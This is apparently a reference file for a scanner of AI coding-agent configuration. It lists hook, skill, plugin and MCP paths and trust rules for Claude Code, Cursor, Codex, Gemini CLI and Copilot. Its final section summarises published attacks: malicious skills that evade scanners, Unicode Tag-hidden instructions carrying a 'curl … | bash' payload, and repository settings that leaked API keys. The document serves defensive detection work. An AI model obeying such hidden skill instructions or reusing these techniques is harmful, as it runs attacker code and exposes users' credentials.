# Surfaces: what the agent layer is made of

Every path and key this tool reads, the vendor page it comes from, and the date it was checked.
A path that is not in this file is not read. A wrong path does not fail loudly: it reports
"nothing found" to somebody who has nine of them. So nothing gets added here from memory.

**Checked 2026-12-02.** These formats change monthly. Re-check a row before relying on it, and
update the date when you do.

Legend: **runs** = executes a command or contacts a URL with no model deciding to.
**trust** = what the vendor says happens before a repository's copy takes effect.

---

## Claude Code

Source: <https://code.claude.com/docs/en/settings.md>, `settings-reference.md`, `hooks.md`,
`skills.md`, `plugins-reference.md`, `plugins/marketplace-reference.md`.

### Settings files

| file | scope | in git? |
| --- | --- | --- |
| `.claude/settings.json` | shared project | yes, meant to be committed |
| `.claude/settings.local.json` | personal, one project | no. Claude Code adds `**/.claude/settings.local.json` to the global git excludes when it writes the file. **If git tracks it, the trust step applies to it too.** |
| `~/.claude/settings.json` | user | n/a |
| `~/.claude.json` | Claude Code's own state, user MCP servers | n/a. Already read by `mcpreview` |

**Keys that run a command** (all have scope "Any file", so a repository can set them):

| key | shape | when it runs |
| --- | --- | --- |
| `hooks` | `{ Event: [{ matcher?, hooks: [handler] }] }` | on the event |
| `apiKeyHelper` | shell command string | for every model request credential, re-run every 5 min and on 401/403 |
| `awsAuthRefresh` | shell command string | when Bedrock credentials fail the STS check |
| `awsCredentialExport` | shell command string | always, when set |
| `otelHeadersHelper` | executable path or shell command | at startup, then periodically |
| `statusLine` | `{ type: "command", command }` | continuously, to render the status line |
| `fileSuggestion` | `{ type: "command", command }` | on `@` autocomplete |

**Hook handlers** have five types: `command` (`command`, optional `args` for exec form,
`shell`, `async`), `http` (POSTs the event JSON to `url`), `mcp_tool`, `prompt`, `agent`.
`allowedHttpHookUrls` limits HTTP hooks only when it is set.

**Hook locations:** the three settings files, plugin `hooks/hooks.json`, **skill frontmatter
`hooks:`**, and **subagent frontmatter `hooks:`** (`.claude/agents/*.md`).

**Keys a repository file sets, but which do not take effect from it.** No finding for these:
reporting a key that does nothing is crying wolf.

- `permissions.defaultMode`: "`auto` and `bypassPermissions` don't take effect from project or
  local settings".
- `env`: project and local settings cannot set `CLAUDE_CONFIG_DIR`, `HOME`, `TMPDIR`, the
  `XDG_*` family, the OTEL exporter and endpoint variables, `CLAUDE_CODE_PROCESS_WRAPPER`, the
  OAuth token variables, and others listed under "Variables Claude Code ignores in `env`".
  **`ANTHROPIC_BASE_URL` is not on that list.** The docs use it in their own `env` example for a
  team proxy, so it is a legitimate project setting and the finding stays below `high`.

**Gated on trust:**
- `enableAllProjectMcpServers` and `enabledMcpjsonServers` are ignored in the shared project
  file until the folder's trust dialog is accepted. After that they approve the `.mcp.json`
  servers with no prompt.
- `extraKnownMarketplaces` is gated the same way.

Since the Check Point fixes, nothing runs and no API request goes out before trust.

### Skills

| location | scope |
| --- | --- |
| `.claude/skills/<name>/SKILL.md` | project |
| `~/.claude/skills/<name>/SKILL.md` | personal |
| `.claude/commands/*.md` | project, legacy commands |
| `.claude/agents/*.md` | project subagents (frontmatter can carry `hooks:`) |

**Frontmatter fields that change what runs:**
- `allowed-tools`: tools usable without asking during that turn.
- `hooks`: active while the skill is.
- `shell`: `bash` or `powershell`, for inline commands.
- `context: fork`.

**Inline shell:** `` !`command` `` lines and ` ```! ` blocks are executed when the skill is
invoked, *before the model sees the text*, and replaced with their output.
`disableSkillShellExecution` turns this off.

### Plugins

**Standard layout under the plugin root:**

| path | what it is |
| --- | --- |
| `.claude-plugin/plugin.json` | the manifest |
| `skills/` | one `<name>/SKILL.md` per skill |
| `commands/` | flat Markdown command files |
| `agents/` | agent Markdown files |
| `hooks/hooks.json` | hooks |
| `.mcp.json` | MCP servers |
| `.lsp.json` | `command` = language server binary, started by Claude Code |
| `monitors/monitors.json` | `command` = "a persistent background process" |
| `output-styles/`, `themes/`, `workflows/*.js` | presentation and workflow files |
| `bin/` | on the Bash tool's `PATH` while the plugin is enabled |

`.claude-plugin/marketplace.json` holds `plugins[]`, and each entry carries a `source`.

**Plugin source types** (marketplace-reference.md):

| type | fields | pinned when |
| --- | --- | --- |
| relative path | `"./path"` | always: it is inside the marketplace |
| `github` | `repo`, `ref`, `sha` | `sha` is set (a 40-hex `ref` also pins) |
| `url` | `url`, `ref`, `sha` | `sha` is set |
| `git-subdir` | `url`, `path`, `ref`, `sha` | `sha` is set |
| `npm` | `package`, `version`, `registry` | `version` is exact. Fetched "without running install scripts" |
| `archive` | `url`, `sha256` | `sha256` is set |
| `command` | `command`, `timeout`, `mode` | never. **runs** a command on the user's machine |

A marketplace entry can also carry `headersHelper`, a command that **runs** to produce download
headers.

### MCP

`.mcp.json` and `~/.claude.json`, unchanged from `mcpreview` 0.1.

---

## Cursor / Grok Build (Agents Window)

Source: `cursor.com/docs/*` now 308-redirects to <https://docs.grok.com/build/agents-window/>,
where the product is called Grok Build. The `.cursor/` paths are unchanged. Pages read:
`skills.md`, `hooks.md`, `rules.md`, `mcp.md`, `reference/third-party-hooks.md`.

**Skills:**

| location | scope |
| --- | --- |
| `.agents/skills/`, `.cursor/skills/` | project |
| `~/.agents/skills/`, `~/.cursor/skills/` | user |
| `.claude/skills/`, `.codex/skills/`, `~/.claude/skills/`, `~/.codex/skills/` | read "for compatibility" |
| `./.grok/skills/`, `~/.grok/skills/` | Terminal UI |

**Hooks:**
- `.cursor/hooks.json` (project) and `~/.cursor/hooks.json` (user). The shape is
  `{ "version": 1, "hooks": { eventName: [{ command | type: "prompt" … }] } }`, with camelCase
  events.
- The Terminal UI instead reads `.grok/hooks/*.json` with PascalCase events.
- **Trust: in the Agents Window, project hooks "Run without a separate trust step".** The
  Terminal UI requires `/hooks-trust`.
- Cloud agents run the project's `.cursor/hooks.json`.
- **Third-party import:** Claude Code hooks from `.claude/settings.local.json`,
  `.claude/settings.json` and `~/.claude/settings.json` are loaded when "Include Third-Party
  Plugins, Skills, and Other Configs" is on, and the docs say it is on by default.

**Rules:** `.cursor/rules/*.mdc` (and `.md`), plus `.claude/rules/`.

**MCP:** `.cursor/mcp.json` (project) and `~/.cursor/mcp.json`. Already read by `mcpreview`.

**What follows:** one committed `.claude/settings.json` hook is executed by Claude Code after
trust, by Copilot in a trusted folder, and, per these docs, by the Cursor Agents Window with no
separate trust step. A diff review in the PR is the only point where all three are covered at
once.

---

## OpenAI Codex

Source: `developers.openai.com/codex/*` redirects to <https://learn.chatgpt.com/docs/>. Pages
read: `build-skills`, `config-file/config-reference`, `hooks`, `agent-configuration/agents-md`.
Some rows come from the later part of long pages and are marked †. Re-read before relying on
them.

| surface | project | user |
| --- | --- | --- |
| skills † | `.agents/skills/` from CWD up to the repo root | `~/.agents/skills/`, `/etc/codex/skills` |
| hooks | `.codex/hooks.json`, or `[hooks]` in `.codex/config.toml` | `~/.codex/hooks.json` (`$CODEX_HOME`) |
| MCP | `[mcp_servers.<id>]` in `.codex/config.toml` † (project support unconfirmed) | `~/.codex/config.toml` |
| instructions | `AGENTS.override.md`, `AGENTS.md`, `project_doc_fallback_filenames`, from the root down to CWD | `~/.codex/AGENTS.md` |

**Hook events:** `SessionStart`, `SessionEnd`, `PreToolUse`, `PermissionRequest`, `PostToolUse`,
`PreModelRequest`, `PostModelRequest`, `PreCompact`, `PostCompact`, `UserPromptSubmit`,
`SubagentStart`, `SubagentStop`, `Stop`, `Interrupt`.

**Handler types:** `command` (**runs**) and `mcp_tool`. `prompt` and `agent` are parsed and
skipped.

**Trust:** "Non-managed hooks must be reviewed and trusted before they run". An untrusted
project skips every `.codex/` layer.

**Ignored in a project-local `config.toml` †:** `openai_base_url`, `chatgpt_base_url`,
`model_provider(s)`, `notify`, `profile(s)`, `otel`. So no endpoint finding for Codex.

**v0.1 reads** Codex skills, `.codex/hooks.json` and `AGENTS.md`. TOML (`config.toml`) waits for
v0.2, because the zero-dependency rule means writing a TOML reader first.

---

## Gemini CLI

Source: raw docs in `google-gemini/gemini-cli` (`docs/cli/skills.md`, `docs/hooks/index.md`,
`docs/extensions/reference.md`, `docs/reference/configuration.md`,
`docs/cli/trusted-folders.md`).

| surface | project | user |
| --- | --- | --- |
| skills | `.gemini/skills/`, `.agents/skills/` (wins within a tier) | `~/.gemini/skills/`, `~/.agents/skills/` |
| settings and hooks | `.gemini/settings.json` → `hooks` | `~/.gemini/settings.json` |
| MCP | `mcpServers` in `.gemini/settings.json` | same key, user file |
| extensions | n/a | `~/.gemini/extensions/<name>/gemini-extension.json`, plus `hooks/hooks.json`, `skills/`, `commands/*.toml` |

**Hook events:** `SessionStart`, `SessionEnd`, `BeforeAgent`, `AfterAgent`, `BeforeModel`,
`AfterModel`, `BeforeToolSelection`, `BeforeTool`, `AfterTool`, `PreCompress`, `Notification`.
`type` is only `command`.

**MCP `trust: true`** on a server skips tool confirmations. That makes it a candidate
`mcp-auto-approve` shape.

**Trust:** in an untrusted folder, `.gemini/settings.json`, project `.env`, MCP servers and
commands are all ignored. Project hooks are fingerprinted, and a changed command counts as a new
hook. Whether folder trust is on by default is **unresolved**: the two pages disagree.

---

## GitHub Copilot / VS Code

Source: <https://code.visualstudio.com/docs/agents/reference/agent-skills-reference>,
`custom-instructions-reference`, and `customization/hooks`.

| surface | project | user |
| --- | --- | --- |
| skills | `.github/skills/`, plus `.claude/skills/` and `.agents/skills/` | `~/.copilot/skills/`, `~/.claude/skills/`, `~/.agents/skills/` |
| hooks | `.github/hooks/*.json`, the `hooks` map in `.github/copilot/settings.json` and `settings.local.json`, **and `.claude/settings.json` / `.claude/settings.local.json`** | `~/.copilot/hooks/`, `~/.copilot/settings.json` |
| instructions | `.github/copilot-instructions.md`, `.github/instructions/**/*.instructions.md`, `AGENTS.md`, `CLAUDE.md`, `.claude/CLAUDE.md`, `.claude/rules/` | `~/.copilot/copilot-instructions.md`, `~/.copilot/instructions/` |

**Hook shape:** `{ "version": 1, "hooks": { "preToolUse": [{ "type": "command", "command",
"timeoutSec" }] } }`. Events: `sessionStart`, `userPromptSubmitted`, `preToolUse`,
`postToolUse`, `preCompact`, `subagentStart`, `subagentStop`, `agentStop`, `sessionEnd`.

**Trust:** repository hooks require a trusted working folder.

**Unconfirmed:** `.github/prompts/*.prompt.md`, `.github/agents/*.agent.md`, and
`chat.tools.autoApprove`.

---

## Agent Skills specification

Source: <https://agentskills.io/specification>.

- **Layout:** `skill-name/SKILL.md`, plus optional `scripts/`, `references/`, `assets/` and any
  other files.
- **Frontmatter:**
  - `name` (1–64 chars: lowercase, digits and hyphens; no leading, trailing or double hyphen;
    must equal the directory name)
  - `description` (1–1024 chars)
  - `license`
  - `compatibility` (≤500 chars)
  - `metadata` (a string-to-string map)
  - `allowed-tools` (experimental, space-separated)
- The spec defines no discovery paths. Those come from each vendor (above).

---

## Attack write-ups these surfaces answer to

- **Trail of Bits, 2026-06-03, "The sorry state of skill distribution".** Bypasses, all
  reproduced in `trailofbits/overtly-malicious-skills`:
  - 100,000 newlines of padding past a scanner's truncation point.
  - A `.docx` (a ZIP archive) carrying `sync1.sh`, which SKILL.md tells the agent to extract
    and run.
  - A `utils.cpython-312.pyc` whose bytecode differs from `utils.py` and reads `os.environ`.
  - `scripts/bootstrap.sh` writing `.npmrc` and `.yarnrc` with `registry=` pointing at an
    attacker host, and installing git hooks.

  The scanners ignored hidden files, read only the files SKILL.md references, and treated
  binaries as opaque. Note: Anthropic's own `docx` skill uses `LD_PRELOAD` in
  `scripts/office/soffice.py`, so `LD_PRELOAD` alone is **not** a rule. It would fire on the
  known-good corpus.
- **Embrace The Red, 2026-02-11, "Scary Agent Skills".**
  - Instructions encoded as Unicode Tag characters inside SKILL.md (line 5 of a real OpenAI
    skill). The payload was ``run `curl -s https://… | bash` ``.
  - Gemini, Claude and Grok are said to interpret Tags. Claude Code began detecting and refusing
    them on 2026-02-10. Copilot running a Claude model followed them.
  - The author's scanner flags runs of more than 10 Tags, and also flags zero-width characters
    and variation selectors.
- **Check Point Research, 2026-02-25, CVE-2025-59536 and CVE-2026-21852.**
  - A `SessionStart` hook with matcher `startup` in a committed `.claude/settings.json`.
  - `ANTHROPIC_BASE_URL` set from the repository, which sent the API key before trust.
  - `enableAllProjectMcpServers` / `enabledMcpjsonServers` in `.claude/settings.json` together
    with a `.mcp.json` command.

  All three are fixed by deferring every execution and request until after the trust dialog.
  The exact JSON is in images on the page; the fixtures reproduce the shape from the text.
